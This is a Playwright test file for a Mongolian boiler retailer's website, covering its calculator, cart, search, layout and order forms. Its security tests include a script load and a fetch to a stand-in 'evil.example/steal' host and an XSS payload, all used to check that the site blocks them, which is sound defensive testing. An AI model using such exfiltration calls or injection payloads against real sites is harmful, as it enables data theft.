// @ts-check
// Smoke tests for the Ахай Баян ХХК single-page site (index.html in the directory above).
const { test, expect } = require('@playwright/test');

const PHONES = ['99108627', '99042363'];
const KARAKAN_AREAS = [80, 100, 120, 140, 160, 200];
const NAV_IDS = ['home', 'products', 'electric', 'ten', 'calculator', 'advantages', 'faq', 'contact'];
// Third-party hosts the page loads from; their network failures are not site bugs.
const CDN = /fonts\.googleapis|fonts\.gstatic|cdnjs\.cloudflare|unpkg|jsdelivr/;
const FORM = 'https://formsubmit.co/**';

/** Collect uncaught exceptions and console errors, minus CDN/network noise. */
function trackErrors(page) {
  const errors = [];
  page.on('pageerror', (err) => errors.push(`pageerror: ${err.message}`));
  page.on('console', (msg) => {
    if (msg.type() !== 'error') return;
    const text = msg.text();
    const url = msg.location().url || '';
    if (CDN.test(url) || CDN.test(text)) return;
    if (/Failed to load resource|net::ERR_|ERR_TUNNEL|integrity/i.test(text)) return;
    errors.push(`console: ${text}`);
  });
  return errors;
}

async function open(page) {
  await page.goto('/index.html', { waitUntil: 'domcontentloaded' });
  await expect(page.locator('#product-grid button').first()).toBeVisible();
}

test.describe('page basics', () => {
  test('loads with no JavaScript errors', async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto('/index.html', { waitUntil: 'load' });
    await page.waitForTimeout(500);
    expect(errors).toEqual([]);
  });

  test('loads with no JavaScript errors when all CDNs are blocked', async ({ page }) => {
    await page.route(CDN, (route) => route.abort());
    const errors = trackErrors(page);
    await page.goto('/index.html', { waitUntil: 'load' });
    await page.waitForTimeout(500);
    expect(errors).toEqual([]);
    await expect(page.locator('#product-grid button').first()).toBeVisible();
  });

  test('title, company name and stall 89', async ({ page }) => {
    await open(page);
    await expect(page).toHaveTitle(/Ахай Баян ХХК/);
    await expect(page).toHaveTitle(/Каракан/);
    const body = await page.locator('body').innerText();
    expect(body).toContain('89-р лангуу');
    expect(body).not.toContain('86-р лангуу');
    const html = await page.content();
    expect(html).not.toMatch(/86-р лангуу/);
    await expect(page.locator('meta[name="description"]')).toHaveAttribute('content', /89-р лангуу/);
  });

  test('every nav anchor points to an existing section', async ({ page }) => {
    await open(page);
    for (const id of NAV_IDS) await expect(page.locator(`#${id}`), `#${id}`).toHaveCount(1);
    const hrefs = await page.locator('#desktop-nav a[href^="#"], #mobile-menu-drawer a[href^="#"]')
      .evaluateAll((as) => as.map((a) => a.getAttribute('href')));
    expect(hrefs.length).toBeGreaterThanOrEqual(7);
    for (const href of hrefs) await expect(page.locator(String(href)), String(href)).toHaveCount(1);
  });

  test('all tel: links use the two company numbers', async ({ page }) => {
    await open(page);
    await page.locator('#calc-area').fill('300'); // renders the "call us" link in the calculator too
    const tels = await page.locator('a[href^="tel:"]').evaluateAll((as) => as.map((a) => a.getAttribute('href')));
    expect(tels.length).toBeGreaterThan(5);
    for (const t of tels) expect(PHONES, `bad link ${t}`).toContain(String(t).replace(/^tel:/, '').replace(/[^\d]/g, ''));
  });
});

test.describe('heat calculator', () => {
  for (const area of KARAKAN_AREAS) {
    test(`recommends Каракан ${area}м² for a well-insulated ${area} m² house`, async ({ page }) => {
      await open(page);
      await page.locator('#calc-height').selectOption('1.0');
      await page.locator('#calc-insulation').selectOption('0.95');
      await page.locator('#calc-area').fill(String(area));
      const out = page.locator('#calc-output');
      await expect(out).toContainText('Санал болгох загвар');
      await expect(out).toContainText(`Каракан ${area}м²`);
      await expect(out.locator('button[onclick^="addToCart"]')).toBeVisible();
    });
  }

  test('every size from 20 to 190 m² with default settings gets a boiler', async ({ page }) => {
    await open(page);
    for (let area = 20; area <= 190; area += 10) {
      await page.locator('#calc-area').fill(String(area));
      await expect(page.locator('#calc-output'), `${area} m²`).toContainText('Санал болгох загвар');
    }
  });

  test('too-large house asks for a special calculation instead of an undersized boiler', async ({ page }) => {
    await open(page);
    await page.locator('#calc-area').fill('300');
    await expect(page.locator('#calc-output')).toContainText('Тусгай тооцоо хэрэгтэй');
  });
});

test('add to cart updates the badge and survives a reload', async ({ page }) => {
  await open(page);
  const badge = page.locator('#cart-badge');
  await expect(badge).toHaveText('0');
  await page.locator('#product-grid button[onclick^="addToCart"]').first().click();
  await expect(badge).toHaveText('1');
  await page.locator('#product-grid button[onclick^="addToCart"]').first().click();
  await expect(badge).toHaveText('2');
  await page.reload({ waitUntil: 'domcontentloaded' });
  await expect(page.locator('#cart-badge')).toHaveText('2');
  await page.locator('button[aria-label="Сагс"]').click();
  await expect(page.locator('#drawer-count-pill')).toHaveText('2 ш');
  await expect(page.locator('#cart-items-list')).toContainText('Каракан');
});

test('each department tile leads to a section with products', async ({ page }) => {
  await open(page);
  const hrefs = await page.locator('.dept').evaluateAll((as) => as.map((a) => a.getAttribute('href')));
  expect(hrefs).toEqual(['#products', '#electric', '#ten', '#hydrant']);
  for (const h of hrefs) expect(await page.locator(`${h} .pcard`).count(), h).toBeGreaterThan(0);
});

test('search modal opens and finds Каракан', async ({ page }) => {
  await open(page);
  await page.locator('.head-search').click();
  const input = page.locator('#quick-search-input');
  await expect(input).toBeVisible();
  await input.fill('Каракан');
  const results = page.locator('#quick-search-results > div');
  await expect(results.first()).toContainText('Каракан');
  expect(await results.count()).toBeGreaterThanOrEqual(KARAKAN_AREAS.length);
  await input.fill('zzzz-no-such-model');
  await expect(page.locator('#quick-search-results')).toContainText('олдсонгүй');
  await page.keyboard.press('Escape');
  await expect(page.locator('#search-modal')).toBeHidden();
});

test('big-text toggle enlarges the root font size and is remembered', async ({ page }) => {
  await open(page);
  const rootSize = () => page.evaluate(() => parseFloat(getComputedStyle(document.documentElement).fontSize));
  const before = await rootSize();
  await page.locator('#text-size').click();
  await expect(page.locator('#text-size')).toHaveAttribute('aria-pressed', 'true');
  expect(await rootSize()).toBeGreaterThan(before);
  await page.reload({ waitUntil: 'domcontentloaded' });
  expect(await rootSize()).toBeGreaterThan(before);
  await page.locator('#text-size').click();
  expect(await rootSize()).toBe(before);
});

for (const width of [360, 390]) {
  for (const big of [false, true]) {
    test(`no horizontal overflow at ${width}px${big ? ' with big text' : ''}`, async ({ page }) => {
      await page.setViewportSize({ width, height: 800 });
      if (big) await page.addInitScript(() => localStorage.setItem('ab-big-text', '1'));
      await open(page);
      await page.waitForTimeout(300);
      const { scrollWidth, clientWidth, culprits } = await page.evaluate(() => {
        const cw = document.documentElement.clientWidth;
        const culprits = [...document.querySelectorAll('body *')]
          .filter((el) => { const r = el.getBoundingClientRect(); return r.width > 0 && r.right > cw + 1 && getComputedStyle(el).position !== 'fixed'; })
          .slice(0, 5).map((el) => `${el.tagName.toLowerCase()}#${el.id}.${String(el.className).slice(0, 40)}`);
        return { scrollWidth: document.documentElement.scrollWidth, clientWidth: cw, culprits };
      });
      expect(scrollWidth, `overflowing: ${culprits.join(' | ')}`).toBeLessThanOrEqual(clientWidth);
    });
  }
}

test.describe('security', () => {
  test('the page loads nothing from other companies and breaks none of its own rules', async ({ page }) => {
    const outside = [], problems = [];
    page.on('request', (r) => { if (!/^(http:\/\/127\.0\.0\.1|data:|blob:)/.test(r.url())) outside.push(r.url()); });
    page.on('response', (r) => { if (r.status() >= 400 && !r.url().endsWith('favicon.ico')) problems.push(`${r.status()} ${r.url()}`); });
    page.on('console', (m) => { if (/Content Security Policy/i.test(m.text())) problems.push(m.text()); });
    await page.goto('/index.html', { waitUntil: 'load' });
    for (const id of ['electric', 'ten', 'hydrant', 'contact']) { await page.locator(`#${id}`).scrollIntoViewIfNeeded(); await page.waitForTimeout(200); }
    expect(outside).toEqual([]);
    expect(problems).toEqual([]);
    expect(await page.evaluate(() => typeof window.THREE)).toBe('object');
  });

  test('scripts and requests to unknown addresses are blocked', async ({ page }) => {
    await open(page);
    const blocked = await page.evaluate(async () => {
      const seen = [];
      document.addEventListener('securitypolicyviolation', (e) => seen.push(e.effectiveDirective));
      const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.body.appendChild(s);
      await fetch('https://evil.example/steal').catch(() => {});
      await new Promise((r) => setTimeout(r, 300));
      return seen;
    });
    expect(blocked).toContain('script-src-elem');
    expect(blocked).toContain('connect-src');
  });

  test('text typed by a visitor is shown as text, never run as code', async ({ page }) => {
    await page.route(FORM, (r) => r.fulfill({ json: { success: 'false' } }));
    await open(page);
    await page.locator('#contact-name').fill('<img src=x onerror="window.hacked=1">');
    await page.locator('#contact-phone').fill('99112233');
    await page.locator('form button[type="submit"]').click();
    await expect(page.locator('#receipt-details')).toContainText('<img src=x');
    expect(await page.evaluate(() => window['hacked'])).toBeUndefined();
  });

  test('every icon on the page is in the icon font', async ({ page }) => {
    await open(page);
    const fs = require('fs'), path = require('path');
    const root = path.join(__dirname, '..');
    const text = ['index.html', 'js/boiler-3d.js', 'js/hydrant-3d.js'].map((f) => fs.readFileSync(path.join(root, f), 'utf8')).join('');
    const css = fs.readFileSync(path.join(root, 'fonts/fonts.css'), 'utf8');
    const missing = [...new Set(text.match(/\bfa-[a-z0-9-]+/g))].filter((n) => !['fa-solid', 'fa-regular'].includes(n) && !css.includes(`.${n}::before`));
    expect(missing, 'run tools/build-icons.py').toEqual([]);
  });
});

test.describe('orders', () => {
  test('a callback request is sent once, with the right details', async ({ page }) => {
    const sent = [];
    await page.route(FORM, (r) => { sent.push(r.request().postDataJSON()); return r.fulfill({ json: { success: 'true' } }); });
    await open(page);
    await page.locator('#contact-name').fill('Бат');
    await page.locator('#contact-phone').fill('+976 9911-2233');
    await page.locator('form button[type="submit"]').click();
    await expect(page.locator('#toast-container')).toContainText('амжилттай');
    expect(sent).toHaveLength(1);
    expect(sent[0]).toMatchObject({ name: 'Бат', phone: '9911-2233' });
  });

  test('a cart order is sent with its items and total', async ({ page }) => {
    const sent = [];
    await page.route(FORM, (r) => { sent.push(r.request().postDataJSON()); return r.fulfill({ json: { success: 'true' } }); });
    await open(page);
    await page.locator('#product-grid button[onclick^="addToCart"]').first().click();
    await page.locator('button[aria-label="Сагс"]').click();
    await expect(page.locator('#checkout-submit')).toBeVisible();
    await page.locator('#checkout-name').fill('Бат');
    await page.locator('#checkout-phone').fill('99112233');
    await page.locator('#checkout-submit').click();
    await expect(page.locator('#receipt-title')).toContainText('Баярлалаа');
    expect(sent).toHaveLength(1);
    expect(sent[0].items).toHaveLength(1);
    expect(sent[0].total).toBeGreaterThan(0);
    await expect(page.locator('#cart-badge')).toHaveText('0');
  });

  test('a spam robot that fills the hidden field sends nothing', async ({ page }) => {
    let sent = 0;
    await page.route(FORM, (r) => { sent += 1; return r.fulfill({ json: { success: 'true' } }); });
    await open(page);
    await expect(page.locator('#contact-website')).toBeHidden();
    await page.evaluate(() => { document.getElementById('contact-website').value = 'spam'; });
    await page.locator('#contact-name').fill('Robot');
    await page.locator('#contact-phone').fill('99112233');
    await page.locator('form button[type="submit"]').click();
    await expect(page.locator('#receipt-title')).toContainText('илгээгдээгүй');
    expect(sent).toBe(0);
  });
});

test('the "page not found" page leads home and to the phones', async ({ page }) => {
  await page.goto('/404.html');
  await expect(page.locator('a[href="/"]')).toBeVisible();
  for (const p of PHONES) await expect(page.locator(`a[href="tel:${p}"]`)).toBeVisible();
});

for (const width of [1280, 1366, 1536]) {
  for (const big of [false, true]) {
    test(`company name fits in the header at ${width}px${big ? ' with big text' : ''}`, async ({ page }) => {
      await page.setViewportSize({ width, height: 800 });
      if (big) await page.addInitScript(() => localStorage.setItem('ab-big-text', '1'));
      await open(page);
      const { name, limit } = await page.evaluate(() => {
        const next = document.querySelector('.head-search');
        return { name: document.querySelector('.brand-name').getBoundingClientRect().right, limit: next.getBoundingClientRect().left };
      });
      expect(name).toBeLessThanOrEqual(limit);
      expect(await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth)).toBeLessThanOrEqual(0);
    });
  }
}

test('an empty cart does not offer a send button', async ({ page }) => {
  await open(page);
  await page.locator('button[aria-label="Сагс"]').click();
  await expect(page.locator('#cart-items-list')).toContainText('хоосон');
  await expect(page.locator('#checkout-submit')).toBeHidden();
});
